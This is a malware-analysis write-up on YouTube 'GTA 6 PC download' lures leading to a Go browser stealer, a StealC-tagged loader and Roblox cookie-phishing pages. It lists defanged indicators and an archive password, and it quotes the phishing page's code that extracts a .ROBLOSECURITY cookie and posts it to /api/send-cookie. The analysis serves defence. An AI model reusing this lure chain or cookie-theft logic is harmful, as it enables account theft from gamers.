---
title: "YouTube \"GTA 6 PC Download\" Videos Lead to a Go Stealer That Contacts the Same Server as an Earlier GitHub Lure (Published November 29, 2026)"
date: 2026-11-29
tags: [stealer, golang, youtube, google-sites, github, gta6, roblox, cookie-theft, malware-distribution, phishing, threat-intel]
---

# YouTube "GTA 6 PC Download" Videos Lead to a Go Stealer That Contacts the Same Server as an Earlier GitHub Lure (Published November 29, 2026)

![type](https://img.shields.io/badge/type-stealer%20(ANY.RUN)-c2410c) ![lure](https://img.shields.io/badge/lure-YouTube%20GTA%206%20videos-6d28d9) ![audience](https://img.shields.io/badge/audience-gamers-4b5563) ![campaigns](https://img.shields.io/badge/campaigns-5%20(A%20to%20E)-4b5563) ![published](https://img.shields.io/badge/published-2026--11--29-1f6feb)

> [!IMPORTANT]
> **Key findings**
> - A YouTube search for "GTA 6 PC download" and "GTA 6 mod menu" turned up five lures (**A to E**), each from a different channel.
> - Campaign A: a pinned comment links a **Google Sites** page and an archive password; the page leads to a **GitHub release** holding `Mono.zip` and `HOUIDz.exe`, which ANY.RUN classifies as a **stealer**.
> - `HOUIDz.exe` accessed Chrome's history, autofill and cookie files, sent about **540 KB** to `nole07[.]tattoo` and contacted `buggergame[.]onl`, the same domain contacted by the GTA 6 GitHub lure's payload.
> - Other lures lead to a password-protected MediaFire archive, a SwissTransfer executable ANY.RUN tags `loader`, `stealc` and `stealer`, and a "HAZER MENU" sign-in page ANY.RUN flags as phishing.
> - Update (December 5): Campaign B's Ash channel also links `rblxhub[.]cc`, a Roblox "Game Copier" page that ANY.RUN rates **malicious (phishing)**. Its code extracts a pasted Roblox `.ROBLOSECURITY` login cookie and posts it to `/api/send-cookie`.

**Contents:** [Campaigns in this write-up](#campaigns-in-this-write-up) · [Campaign A: Phantaso → "MONO" → HOUIDz.exe](#campaign-a-phantaso--mono--houidzexe) · [Campaigns B to E: other lures found in the same search](#campaigns-b-to-e-other-lures-found-in-the-same-search) · [Status (rechecked 2026-11-30, 00:42–00:49 UTC)](#status-rechecked-2026-11-30-00420049-utc) · [Indicators of compromise](#indicators-of-compromise) · [Sources](#sources)

**TL;DR:** A YouTube search for "GTA 6 PC download" and "GTA 6 mod menu" returns several videos that link to downloads. The clearest chain starts with a video whose pinned comment links a Google Sites page and gives an archive password. The page passes the visitor to a GitHub release holding `Mono.zip`. Inside is `HOUIDz.exe`, a Go program that **ANY.RUN classifies as a stealer**. In the sandbox it accessed Chrome's history, autofill and cookie files (ANY.RUN flags "possible stealing from browsers"), zipped a browser-extension folder, and sent about 540 KB to `nole07[.]tattoo`. It also contacted `buggergame[.]onl`, **the same domain contacted by the payload of the "GTA 6 Full Build" GitHub lure** covered in an earlier write-up. Other videos in the same search lead to a password-protected 115 MB archive on MediaFire, an executable on SwissTransfer that ANY.RUN tags `loader`, `stealc` and `stealer`, and a sign-in page titled "HAZER MENU – VIP INJECTOR" that ANY.RUN flags as phishing.

> [!CAUTION]
> **There is no PC release of GTA 6.** A "PC download", "installer" or "port" of it cannot be the real game.

---

## Campaigns in this write-up

The YouTube search turned up five separate lures, each from a different channel. They are labeled **A** to **E**. Every section heading, figure caption and image folder carries the campaign letter, so screenshots from one campaign are not mixed up with another.

| | Campaign | Channel(s) | Leads to | Images |
|---|---|---|---|---|
| **A** | "MONO" | Phantaso (`@ardaltunel`) | Google Sites → GitHub release `Mono.zip` → `HOUIDz.exe` (ANY.RUN: stealer) | [`images/youtube-gta6/a-phantaso-mono/`](images/youtube-gta6/a-phantaso-mono/) |
| **B** | CosmoLoader / skillnorequired | Ash (`@lukesss-w2z`), Slake Salgger (`@SlakeSlagger`) | MediaFire `CosmoLoader.zip`; `skillnorequired[.]cc`; Ash's later uploads → `rblxhub[.]cc` Roblox cookie page (ANY.RUN: phishing) | [`images/youtube-gta6/b-ash-slake-cosmoloader/`](images/youtube-gta6/b-ash-slake-cosmoloader/) |
| **C** | GTA 6 PORT | GTA 6 PORT (`@gta_6_port`) | `goo[.]su` → SwissTransfer `setup_port.exe` (ANY.RUN: loader, stealc, stealer) | [`images/youtube-gta6/c-gta6-port/`](images/youtube-gta6/c-gta6-port/) |
| **D** | HAZER MENU | AKINORI MENU (`@akinorimenu705`) | `xhardhempus[.]net` → `/hazermenu/` sign-in page (ANY.RUN: phishing) | [`images/youtube-gta6/d-akinori-hazermenu/`](images/youtube-gta6/d-akinori-hazermenu/) |
| **E** | Renamed channel | `@desertv103` | "mod menu" and software-crack playlists; no download link found | [`images/youtube-gta6/e-desertv103/`](images/youtube-gta6/e-desertv103/) |

Campaign A is analyzed in full first; campaigns B to E follow.

---

## Campaign A: Phantaso → "MONO" → `HOUIDz.exe`

### A. Summary

| | |
|---|---|
| **Lure** | YouTube video `L-Pi0LHQ_Zo`, "GTA 6 PC Download \| How to Get GTA 6 on PC (2026 Tutorial)", channel Phantaso (`@ardaltunel`) |
| **Landing page** | `sites.google[.]com/view/neoncoree/`, titled "MONO" |
| **Download** | `github[.]com/SparkGoldsmith/czxczx/releases/download/z/Mono.zip` (repository previously named `iaqhroec`) |
| **Archive** | `Mono.zip`, password `0926` |
| **Payload** | `HOUIDz.exe`: Go program, ANY.RUN verdict malicious, tags `golang`, `stealer`, `arch-scr`. No family named |
| **Domains contacted** | `nole07[.]tattoo` (17 POSTs, ~540 KB sent), `buggergame[.]onl` (10 POSTs); both behind Cloudflare |
| **Overlap with earlier activity** | the payload of the "GTA 6 CyberLeek Full Build" GitHub lure also contacted `buggergame[.]onl` (ANY.RUN 8b1af66c) |
| **Sandbox report** | [ANY.RUN task c507c1ff](https://app.any.run/tasks/c507c1ff-a58f-425a-ae6c-23bec3b4e346) (Windows 10 x64, 2026-11-29, verdict: malicious) |

---

### A. Infection chain


```mermaid
%%{init: {"flowchart": {"wrappingWidth": 360, "nodeSpacing": 40, "rankSpacing": 35}}}%%
flowchart TB
    subgraph LU["Lure"]
        direction TB
        L1(["<b>YouTube video</b><br/>Phantaso (@ardaltunel), GTA 6 PC Download"])
        L2(["<b>Pinned comment</b><br/>sites[.]google[.]com/view/neoncoree/<br/>#quot;Password: 0926#quot;"])
        L3(["<b>#quot;MONO#quot; Google Sites page</b><br/>DOWNLOAD SOFTWARE"])
        L4(["<b>google.com/url</b><br/>Google redirect wrapper"])
        L5(["<b>GitHub release</b><br/>SparkGoldsmith/czxczx, Mono.zip<br/>2.5 MB, password 0926"])
        L1 --> L2 --> L3 --> L4 --> L5
    end
    subgraph P["Payload: HOUIDz.exe"]
        direction TB
        P1(["<b>Setuuup\HOUIDz.exe</b><br/>Go program, ANY.RUN: stealer"])
        P2(["<b>Browser data</b><br/>Chrome History, Web Data, Cookies;<br/>Chrome window closes"])
        P3(["<b>%TEMP% extension-folder zip</b>"])
        P4(["<b>POST nole07[.]tattoo</b><br/>17 requests, about 540 KB out"])
        P5(["<b>POST buggergame[.]onl</b><br/>also contacted by the GTA 6<br/>GitHub lure payload"])
        P1 --> P2 --> P3 --> P4
        P1 --> P5
    end
    L5 --> P1
    class L1,L2,L3,L5 lure
    class L4 legit
    class P1,P2,P3,P4,P5 mal
    classDef lure fill:#4c1d95,stroke:#c4b5fd,color:#f5f3ff
    classDef legit fill:#374151,stroke:#9ca3af,color:#f9fafb
    classDef decoy fill:#1e3a8a,stroke:#93c5fd,color:#eff6ff
    classDef mal fill:#7f1d1d,stroke:#fca5a5,color:#fef2f2
    classDef unk fill:#111827,stroke:#6b7280,color:#d1d5db,stroke-dasharray:5 5
```

*Campaign A chain as recorded in the ANY.RUN runs. `Mono.zip` is password-protected (`0926`), so antivirus cannot scan it in transit. Purple: lure. Grey: legitimate file or service. Blue: what the user sees. Red: malicious activity.*

<details>
<summary>Text version of the chain</summary>

```
youtube[.]com/watch?v=L-Pi0LHQ_Zo                         lure video (Phantaso, @ardaltunel)
  └─ pinned comment: sites[.]google[.]com/view/neoncoree/  "Password: 0926"
       └─ "MONO" page → DOWNLOAD SOFTWARE
            └─ google.com/url?q=…                        Google redirect wrapper
                 └─ github[.]com/SparkGoldsmith/iaqhroec/releases/download/z/Mono.zip
                      └─ 301 → github[.]com/SparkGoldsmith/czxczx/…  (repo renamed)
                           └─ Mono.zip  (2.5 MB, password 0926, opened in WinRAR)
                                ├─ Setuuup\HOUIDz.exe     Go program, ANY.RUN: stealer (7.6 MB)
                                └─ Setuuup\DLL\           Microsoft runtime DLLs
                                     HOUIDz.exe
                                       ├─ starts msedge.exe and powershell.exe; Chrome window closes
                                       ├─ accesses Chrome History, Web Data, Cookies
                                       ├─ %TEMP%\cfmepkojgnkahbmgablgdahdomjdppgf.zip
                                       ├─ POST hxxps://nole07[.]tattoo/    (×17, ~540 KB out)
                                       └─ POST hxxps://buggergame[.]onl/   (×10)
```

</details>

#### A1. The video

The video was uploaded on November 24, 2026, and had about 2,000 views when checked. It shows a "GTA 6" installation. The uploader's pinned comment reads, in full:

> hxxps://sites[.]google[.]com/view/neoncoree/ Password: 0926

The channel, Phantaso (`@ardaltunel`, about 1,100 subscribers), carries YouTube's Official Artist badge.

![Campaign A: The Phantaso "GTA 6 PC Download" video](images/youtube-gta6/a-phantaso-mono/a-01-phantaso-video.jpg)
*Campaign A: The Phantaso video. Captured muted; viewer account details redacted.*

#### A2. The Google Sites page

![Campaign A: The "MONO" Google Sites page, viewed inside the ANY.RUN sandbox](images/youtube-gta6/a-phantaso-mono/a-02-mono-google-site.jpg)
*Campaign A: The "MONO" Google Sites page, viewed inside the ANY.RUN sandbox.*

The page is titled "MONO" and says "Software that changes the gaming world", with a DOWNLOAD SOFTWARE button and the archive password. The button is a normal Google Sites link, so Google wraps it in its own `google.com/url?q=` redirect. The target is a GitHub release download:

```
hxxps://github[.]com/SparkGoldsmith/iaqhroec/releases/download/z/Mono.zip
```

GitHub answers with a 301 redirect to `SparkGoldsmith/czxczx`, because the repository has been renamed. The file itself comes from `release-assets.githubusercontent[.]com`.

#### A3. The GitHub account

| Item | Value |
|---|---|
| Account | `SparkGoldsmith`, created 2026-06-26 |
| Repository | `czxczx` (previously `iaqhroec`), created 2026-06-26, contains no code |
| Release | tag `z`, published 2026-11-28; titled "c" when checked on November 29 |
| Assets | `Mono.zip`, `w6IErW.rar` and `Rar.exe` (a genuine, signed WinRAR command-line tool) |

Assets were replaced on November 29, the same day as this analysis, which changed their hashes. The video itself shows an earlier download link on a different GitHub account, `trenchskinkrefinery/bvvmuwbo`, which had already been removed when checked. The archive was replaced once more at 21:47 UTC on November 29 (new SHA-256 `f957ecca…`). The sandbox downloaded the file at about 21:43 UTC. The last release metadata recorded before that time lists `Mono.zip` as 2,616,623 bytes with SHA-256 `35dc40e2…`; the file was not hashed inside the sandbox.

![Campaign A: GitHub release "C" on SparkGoldsmith/czxczx, tag z, marked Latest, with 5 assets](images/youtube-gta6/a-phantaso-mono/a-03-github-release.jpg)
*Campaign A: The GitHub release, viewed inside ANY.RUN, after the November 29 re-upload. The page counts 5 assets; the file list was still loading.*

#### A4. The archive

![Campaign A: Contents of Mono.zip after extraction: HOUIDz.exe and a DLL folder](images/youtube-gta6/a-phantaso-mono/a-04-mono-archive-contents.jpg)
*Campaign A: Contents of `Mono.zip` after extraction with the password from the Google Sites page.*

The downloaded `Mono.zip` was 2,556 KB and opened with the password `0926`. Antivirus engines cannot scan the contents of a password-protected archive. It unpacks to a folder named `Setuuup` containing:

| File | Size | MD5 |
|---|---|---|
| `HOUIDz.exe` | 7.6 MB | `dde97257d6e593c1949cfd546926f49d` |
| `DLL\msvcp140.dll` | 551 KB | `a9ba9f574c532029f72626398082fce4` |
| `DLL\msvcp140_1.dll` | 45 KB | `7c4f705ccdaca59c6dec944a2a89eed5` |
| `DLL\api-ms-win-core-*.dll` (4 files) | 32 KB each | listed in the IOC section |

The DLL folder holds files with the names of Microsoft C++ runtime libraries. They were not compared against the genuine Microsoft files, and whether `HOUIDz.exe` uses them was not tested.

#### A5. The payload: HOUIDz.exe

`HOUIDz.exe` is a Go program. ANY.RUN reports its code signature as untrusted and scores it 100/100. In the sandbox, ANY.RUN recorded that it:

- started Microsoft Edge (with a tree of child processes) and PowerShell. The open Chrome window closed shortly afterwards; which process closed it was not identified;
- **accessed Chrome's data files** `History`, `Web Data` (saved form and autofill data) and `Network\Cookies`. ANY.RUN records all three under the process's file activity and flags "possible stealing from browsers";
- **created** `%TEMP%\cfmepkojgnkahbmgablgdahdomjdppgf.zip` (62 KB). The name has the format of a Chrome extension ID; its contents were not examined;
- **wrote `Secure Preferences.bak`** (14 KB) in Chrome's profile folder;
- searched the installed software and read the computer name and language settings (ANY.RUN indicators);
- matched a YARA rule for screenshot functionality.

![Campaign A: After HOUIDz.exe ran: Chrome has been closed and is gone from the taskbar](images/youtube-gta6/a-phantaso-mono/a-05-after-execution-chrome-closed.jpg)
*Campaign A: Shortly after `HOUIDz.exe` started, the Chrome window was gone from the taskbar.*

ANY.RUN also shows the indicators "possible stealing from notes" and "possible stealing of cloud data". No persistence was recorded during the 310-second run.

#### A6. Network activity

![Campaign A: HOUIDz.exe HTTP requests to nole07[.]tattoo and buggergame[.]onl](images/youtube-gta6/a-phantaso-mono/a-06-houidz-http-requests.png)
*Campaign A: HTTPS requests made by `HOUIDz.exe` in the sandbox.*

`HOUIDz.exe` made 27 HTTPS POST requests to two domains, both behind Cloudflare:

| Domain | Requests | IP seen | Traffic | Registered |
|---|---|---|---|---|
| `nole07[.]tattoo` | 17 | 104.21.8[.]151 | ~540 KB sent, 235 KB received | 2026-11-21 15:53 UTC, NameSilo |
| `buggergame[.]onl` | 10 | 104.21.67[.]154 | ~5 KB sent | 2026-11-21 15:10 UTC, Namecheap |

The requests to `nole07[.]tattoo` began about two seconds after the browser files were accessed. Requests to `buggergame[.]onl` were 84–90 bytes each, with 11-byte responses.

A recheck at about 23:10 UTC on November 29 found `nole07[.]tattoo` returning Cloudflare error 521 (origin server down), while `buggergame[.]onl` was still up behind a default nginx page.

![Campaign A: nole07[.]tattoo returning Cloudflare error 521](images/youtube-gta6/a-phantaso-mono/a-07-nole07-cloudflare-521.jpg)
*Campaign A: `nole07[.]tattoo` at 23:09 UTC: Cloudflare is answering, but the origin is down.*

![Campaign A: buggergame[.]onl serving a default "Welcome to nginx!" page](images/youtube-gta6/a-phantaso-mono/a-08-buggergame-nginx-default.jpg)
*Campaign A: `buggergame[.]onl` opened in a browser shows a default nginx page; `HOUIDz.exe` sent its POST requests to the same domain.*

#### A7. Link to the earlier GitHub lure

The earlier write-up, [Fake "GTA 6 Full Build" on GitHub Ships a Stealer-Detected DLL Beside a Legitimate Program](gta6-github-lure-go-stealer.md), described a different delivery route: a GitHub organization page, three redirects and a ZIP that side-loads a malicious DLL into a renamed copy of PotterDraw. The payloads have a lot in common:

| | Earlier GitHub lure (2026-11-23) | This YouTube lure (2026-11-29) |
|---|---|---|
| Theme | "GTA 6 Full Build" | "GTA 6 PC Download" |
| Hosting | GitHub organization page + GitHub Pages redirect | YouTube → Google Sites → GitHub release |
| Payload | `d3dx9_26.dll`, side-loaded by `install.exe` | `HOUIDz.exe`, run directly |
| Language | Go | Go |
| Behavior | accesses Chrome cookies, autofill, history | accesses Chrome cookies, autofill, history |
| Large upload | `vibhe0[.]tattoo`, ~656 KB | `nole07[.]tattoo`, ~540 KB |
| Second domain | **`buggergame[.]onl`** | **`buggergame[.]onl`** |

Observed overlaps: both payloads are Go programs, both accessed the same Chrome files, both sent the larger upload to a `.tattoo` domain, and both contacted `buggergame[.]onl`. Neither sandbox named a malware family.

---

## Campaigns B to E: other lures found in the same search

These came from the same YouTube searches on November 29, 2026. Campaign A (above) and campaign C have been run in a sandbox to the payload; the others are listed with what is known so far.

| | Channel | Video | Where it leads | Status |
|---|---|---|---|---|
| **B** | Ash (`@lukesss-w2z`) and Slake Salgger (`@SlakeSlagger`) | `YfKKWJr_3Cw`, `GwB42G_a0xk`: same recording, same description | MediaFire `CosmoLoader.zip` (115 MB, password-protected, 0/58 on VirusTotal because it cannot be scanned, 129 downloads on November 29); `skillnorequired[.]cc`, a game-cheat store advertising "undetectable" mods (15/94 on VirusTotal) | not yet run (password not recovered) |
| **C** | GTA 6 PORT (`@gta_6_port`) | `oc8EXSeQGtY`, uploaded the same day | `goo[.]su/kjY04U` → SwissTransfer `setup_port.exe` (1.8 MB executable; the transfer page said it expired in one day) | ANY.RUN ([40f629c2](https://app.any.run/tasks/40f629c2-ba13-4f17-a5ff-127107f68172)) verdict malicious, tags `loader`, `stealc`, `stealer`; 9/68 on VirusTotal (`trojan.hyjl/rdml`). It ran for 0.3 s in the sandbox, checked the system language and exited with no network traffic; VirusTotal tags it `detect-debug-environment` |
| **D** | AKINORI MENU (`@akinorimenu705`) | `c8W-gOMo1ig`, `WakU12zg0Bo` | `xhardhempus[.]net` article → rekonise.com "subscribe to unlock" → `xhardhempus[.]net/hazermenu/`, a "HAZER MENU – VIP INJECTOR" sign-in page that ANY.RUN's machine-learning check flags as phishing ([ff3079e3](https://app.any.run/tasks/ff3079e3-46be-4c5b-91d5-27e8b3285826)) | flagged phishing; reported to Cloudflare |
| **E** | `@desertv103` | playlists | a channel with 366K subscribers and 748 videos, mostly older Bengali uploads, now named "GTA 6 Mod Menu" with "mod menu" and software-crack playlists | no download link found |

### Campaign B: Ash and Slake Salgger (`CosmoLoader.zip`, `skillnorequired[.]cc`)

![Campaign B: Slake Salgger video description linking skillnorequired[.]cc](images/youtube-gta6/b-ash-slake-cosmoloader/b-01-slake-description.jpg)
*Campaign B: Slake Salgger's copy of the video: `DOWNLOAD: hxxps://skillnorequired[.]cc` (viewed inside ANY.RUN).*

![Campaign B: MediaFire page for CosmoLoader.zip, 114.94 MB, uploaded 2026-11-24](images/youtube-gta6/b-ash-slake-cosmoloader/b-02-mediafire-cosmoloader.jpg)
*Campaign B: The MediaFire file linked from Ash's copy: 114.94 MB, uploaded November 24.*

#### B1. Ash's other uploads: `rblxhub[.]cc` "Game Copier" (checked December 5, 2026)

After `YfKKWJr_3Cw` was removed, the Ash channel was still online on December 5 with 35 subscribers and 25 videos, all posted about 11 days earlier. Titles include AI video/photo generator "All Models in One App", "Secret AI App ... [UNLIMITED]" and Roblox ones such as "COPY ANY ROBLOX GAME | No Key". The descriptions of 17 of the 25 videos were read:

| Link in description | Videos |
|---|---|
| MediaFire folder `cosmohack2026` (the folder that held campaign B's `CosmoLoader.zip`) | `navFpiG3Hio`, `HVDtAlJWeDI`, `w1cvf_nQCyc`, `MQipDFQKQO8`, `cFW6HG0MLYQ` and others |
| `hxxps://rblxhub[.]cc` | `uXYunVpmqbk`, `XdwOwvQeavM`, `xH7V7GG3Q9g` |
| `rbxstudiohelp[.]cc` | `cahgxZtKgtg`, `4zJvnq-sYdM` |
| `rblxtool[.]pro` | `0P1R3Khvgwc`, `cA23-fkXNsk` |
| none | `yycKN67XRcA`, `oSk9TRzHhCY`, `xhLooWRhA9g`, `KQL8ZrNeQnQ`, `Kdmtqv5b1dQ` |

The MediaFire folder was not rechecked after November 30, when it listed "No files found".

- **Domain:** `rblxhub[.]cc` was registered on July 1, 2026 (registrar CNOBIN INFORMATION TECHNOLOGY LIMITED, Cloudflare nameservers). VirusTotal: 12/92, flagged phishing/malicious.
- **Cloudflare warning:** opening `/game-copier` in ANY.RUN first shows Cloudflare's "Warning: Suspected Phishing — This website has been reported for potential phishing" page.
- **ANY.RUN verdict:** malicious activity, tags `phishing` and `possible-phishing`, Suricata rule "Possible Social Engineering Attempted – Suspected Phishing Domain" ([46385563](https://app.any.run/tasks/46385563-fde8-4630-852f-15536a197ebf), [4e1ba5f4](https://app.any.run/tasks/4e1ba5f4-cee1-49b6-8514-ef2bbffe9e17)).
- **The page:** headed "RBXHub". It asks visitors to "Paste your PowerShell script below" into a single input box, then click "Launch Process". The input is a password-type field.

![Campaign B: rblxhub[.]cc Game Copier page asking for a PowerShell script](images/youtube-gta6/b-ash-slake-cosmoloader/b-03-rblxhub-game-copier.jpg)
*Campaign B: `rblxhub[.]cc/game-copier` inside ANY.RUN: "Paste your PowerShell script below and let our engine handle the rest."*

The submit handler is in the page's JavaScript (`/_next/static/chunks/0csr2szuzd0nf.js`). Read in Chrome DevTools inside the sandbox VM, it:

1. Runs a regular expression on the pasted text to pull out a `.ROBLOSECURITY` cookie value beginning `_|WARNING:-DO-NOT-SHARE-THIS.`, the format of Roblox's login cookie.
2. If no such value is found, shows "Invalid cookie! (not authenticated)" and stops.
3. Otherwise shows "Validating… Please wait…" and sends the value with `fetch("/api/send-cookie", {method: "POST", body: JSON.stringify({cookie: …})})`.
4. Shows "Done" if the server accepts it, or "Too fast" / "Rate limited" on HTTP 429.

![Campaign B: page code extracting the .ROBLOSECURITY value](images/youtube-gta6/b-ash-slake-cosmoloader/b-05-rblxhub-cookie-regex.jpg)
*Campaign B: the handler's regular expression for the `.ROBLOSECURITY` value (DevTools, inside ANY.RUN).*

![Campaign B: page code posting the cookie to /api/send-cookie](images/youtube-gta6/b-ash-slake-cosmoloader/b-06-rblxhub-send-cookie-post.jpg)
*Campaign B: the extracted value is sent as JSON to `/api/send-cookie`.*

A test line holding an obviously fake placeholder value was submitted. The page answered "Invalid cookie! (not authenticated)", and DevTools recorded no request. The sandbox's keyboard input altered shifted characters, so the text did not reach the format the page checks for. **A live request to `/api/send-cookie` was therefore not captured.** What is shown above is the page's own code.

![Campaign B: Invalid cookie error after the test submission](images/youtube-gta6/b-ash-slake-cosmoloader/b-04-rblxhub-invalid-cookie.jpg)
*Campaign B: the page's response to the test submission, with DevTools Network open and empty.*

The site's home page lists three more tools: "Clothing Copier", "Item Giver" and "Follower Bot". In a fourth run ([85ce4ccf](https://app.any.run/tasks/85ce4ccf-5ab5-499b-baf9-10c50df00188)):
- The home page sent `POST /api/visit` when it loaded.
- `/item-giver` showed the same Cloudflare "Suspected Phishing" warning, and ANY.RUN again rated the run malicious. Cloudflare's "Verify you are human" check did not pass in the sandbox, so the page behind it was not seen.
- The other two tools were not reached.

**`rbxstudiohelp[.]cc`**, also linked from Ash's videos (VirusTotal 1/92), runs the same code ([ANY.RUN 47c41d9c](https://app.any.run/tasks/47c41d9c-8448-4dc1-bc06-046d6a0ed324); verdict "No threats detected", with no Cloudflare warning).
- The site is branded "StudioHelper – The #1 Roblox Studio Toolset". It offers "Chat Lock Bypass" and an "Uncopylocked Games Extractor".
- The extractor page says "Paste your cookie in the box below, then click "Extract Game!"".
- Its JavaScript has the same handler as `rblxhub[.]cc`: a `.ROBLOSECURITY` regular expression, then `fetch("/api/send-cookie", {method: "POST", … JSON.stringify({cookie: …})})`, plus the same `/api/visit` call.
- Nothing was submitted on this site.

![Campaign B: rbxstudiohelp[.]cc Uncopylocked Games Extractor asking for a cookie](images/youtube-gta6/b-ash-slake-cosmoloader/b-07-rbxstudiohelp-game-extractor.jpg)
*Campaign B: `rbxstudiohelp[.]cc/tool/game-extractor`: "Paste your cookie in the box below".*

![Campaign B: DevTools search showing /api/send-cookie and /api/visit on rbxstudiohelp[.]cc](images/youtube-gta6/b-ash-slake-cosmoloader/b-08-rbxstudiohelp-api-search.jpg)
*Campaign B: DevTools search on `rbxstudiohelp[.]cc`: the same `/api/send-cookie` and `/api/visit` calls as `rblxhub[.]cc`.*

The third domain, `rblxtool[.]pro` (VirusTotal 0/92), uses the same registrar and Cloudflare nameservers. It was not run in a sandbox.

### Campaign C: GTA 6 PORT (`setup_port.exe`)

![Campaign C: GTA 6 PORT video with goo[.]su link in the description](images/youtube-gta6/c-gta6-port/c-01-gta6port-video.jpg)
*Campaign C: the GTA 6 PORT video, watermarked gameplay with `goo[.]su/kjY04U` in the description.*

![Campaign C: Windows Unknown Publisher warning for setup_port.exe](images/youtube-gta6/c-gta6-port/c-02-setup_port-unknown-publisher.jpg)
*Campaign C: `setup_port.exe` in the sandbox: Windows shows "Unknown Publisher".*

### Campaign D: AKINORI MENU ("HAZER MENU", `xhardhempus[.]net`)

![Campaign D: AKINORI video showing xhardhempus[.]net/hazermenu links in a PS5 chat](images/youtube-gta6/d-akinori-hazermenu/d-01-akinori-hazermenu-link.jpg)
*Campaign D: AKINORI MENU's video advertises `xhardhempus[.]net/hazermenu` inside a PS5 chat.*

![Campaign D: HAZER MENU VIP INJECTOR sign-in page on xhardhempus[.]net](images/youtube-gta6/d-akinori-hazermenu/d-02-hazermenu-vip-portal.jpg)
*Campaign D: The "HAZER MENU – VIP INJECTOR" page that asks visitors to sign in (viewed inside ANY.RUN).*

### Campaign E: `@desertv103`

![Campaign E: @desertv103 channel renamed GTA 6 Mod Menu with crack playlists](images/youtube-gta6/e-desertv103/e-01-desertv103-playlists.jpg)
*Campaign E: The @desertv103 channel (366K subscribers, mostly older Bengali uploads), now named "GTA 6 Mod Menu".*

### Common patterns across campaigns A to E

The common patterns across these videos:

- **Password-protected archives**, which antivirus engines cannot scan.
- **Trusted hosting**: Google Sites, GitHub, MediaFire and SwissTransfer rather than attacker-owned domains.
- **New or renamed channels**, with the link in the description or a pinned comment by the uploader.
- **Rotating files**: the GitHub assets were replaced while this research was under way.

---

## Status (rechecked 2026-11-30, 00:42–00:49 UTC)

*The YouTube and `nole07[.]tattoo` rows were rechecked on December 8, 2026; the `rblxhub[.]cc` row is from December 5; the other rows are as at November 30.*

| Campaign | Item | Status | How checked |
|---|---|---|---|
| A, B, D | YouTube videos `L-Pi0LHQ_Zo` (Phantaso, 1.1K subscribers, 2,482 views), `GwB42G_a0xk` (Slake Salgger, 748 subscribers, 434 views), `c8W-gOMo1ig` and `WakU12zg0Bo` (AKINORI MENU, 356 subscribers, 1,764 and 482 views) | online on December 8, 2026. All four were reported "Spam or misleading" on November 30; YouTube report history still shows "Live". The `GwB42G_a0xk` description still links `skillnorequired[.]cc`; the `L-Pi0LHQ_Zo` description now reads "CHECK THE PINNED COMMENT FOR DOWNLOAD!"; the two AKINORI descriptions are now empty | YouTube report history / oEmbed / watch pages (December 8) |
| B | YouTube video `YfKKWJr_3Cw` (Ash) | removed — reported "Spam or misleading" on November 29; on December 3, 2026 YouTube report history shows "Removed" and oEmbed returns 404. The Ash channel itself (`@lukesss-w2z`) was still online on December 5 with 35 subscribers and 25 videos (see B1) | YouTube report history / oEmbed / channel page |
| C | YouTube video `oc8EXSeQGtY` ("GTA 6 PC Download now \| ACTUALLY WORKS") | removed — reported "Spam or misleading"; on November 30 the watch page showed "This video has been removed" and oEmbed returned 404 (15:08 UTC); YouTube report history shows "Removed". On December 5 the GTA 6 PORT channel showed 1 subscriber and no videos | YouTube oEmbed / report history / channel page |
| E | YouTube channel `@desertv103` | online on December 3, 2026, still named "GTA 6 Mod Menu" | channel page title |
| A | `sites.google[.]com/view/neoncoree/` | online, "MONO" page with DOWNLOAD SOFTWARE | [ANY.RUN 56afb293](https://app.any.run/tasks/56afb293-42c0-4763-9b16-040169f34685) |
| A | `github[.]com/SparkGoldsmith/czxczx` | online; release assets unchanged since 21:47 UTC (`Mono.zip` `f957ecca…`, 13 downloads) | GitHub API |
| A | `nole07[.]tattoo` | on registrar hold (`client hold`) on December 8, 2026; on November 30 it returned Cloudflare error 521 (origin down) | [ANY.RUN 734a2095](https://app.any.run/tasks/734a2095-093e-4352-a7b5-ed1ab2702fbf) |
| A | `buggergame[.]onl` | online, default "Welcome to nginx!" page | [ANY.RUN 1560865e](https://app.any.run/tasks/1560865e-821b-43dc-a005-b64849a6ddba) |
| C | SwissTransfer `01a226ce-…` (`setup_port.exe`) | online, "Expires in 1 day" | [ANY.RUN 5e0f1c45](https://app.any.run/tasks/5e0f1c45-01bd-4173-b9c9-3e278de280b5) |
| B | `rblxhub[.]cc/game-copier` (linked from Ash's `uXYunVpmqbk`, `XdwOwvQeavM`, `xH7V7GG3Q9g`) | online on December 5, 2026, behind Cloudflare's "Suspected Phishing" warning; Ash channel online (35 subscribers, 25 videos); not yet reported | [ANY.RUN 4e1ba5f4](https://app.any.run/tasks/4e1ba5f4-cee1-49b6-8514-ef2bbffe9e17) |
| B | MediaFire `CosmoLoader.zip` (folder `cosmohack2026`) | reported to MediaFire; on November 30 at 14:18 UTC MediaFire replied (request #1221644) that it "reviewed and processed" the report and "took the necessary measures to ensure that the reported content is appropriately flagged." At 15:08 UTC the file page showed a MediaFire malware advisory ("PROCEED WITH CAUTION" / "Download at Your Own Risk", file "detected as malicious") and the folder page listed "No files found." | MediaFire file/folder page |
| D | `xhardhempus[.]net/hazermenu/` | Cloudflare showed a "Warning: Suspected Phishing" interstitial before the page; on November 30 at 03:09 UTC Hostinger replied to our report that "the listed service(s) have been suspended" (not re-checked since) | [ANY.RUN daaf5422](https://app.any.run/tasks/daaf5422-b700-4f90-8151-97463e22ecdb) |

![Campaign D: Cloudflare "Suspected Phishing" warning on xhardhempus[.]net/hazermenu/](images/youtube-gta6/d-akinori-hazermenu/d-03-cloudflare-phishing-warning.jpg)
*Campaign D: `xhardhempus[.]net/hazermenu/` on November 30 at 00:48 UTC: Cloudflare shows "Warning: Suspected Phishing — This website has been reported for potential phishing."*

---

## Indicators of compromise

### URLs and domains

| Indicator | Role |
|---|---|
| `hxxps://www.youtube[.]com/watch?v=L-Pi0LHQ_Zo` | lure video |
| `hxxps://sites.google[.]com/view/neoncoree/` | landing page ("MONO") |
| `hxxps://github[.]com/SparkGoldsmith/iaqhroec/releases/download/z/Mono.zip` | download (old repository name) |
| `hxxps://github[.]com/SparkGoldsmith/czxczx/releases/download/z/Mono.zip` | download |
| `nole07[.]tattoo` | contacted by `HOUIDz.exe` (17 POSTs, ~540 KB sent) |
| `buggergame[.]onl` | contacted by `HOUIDz.exe` (10 POSTs) and by the earlier GitHub lure's payload |
| `hxxps://rblxhub[.]cc/game-copier` | Roblox "Game Copier" page linked from Ash's videos (campaign B) |
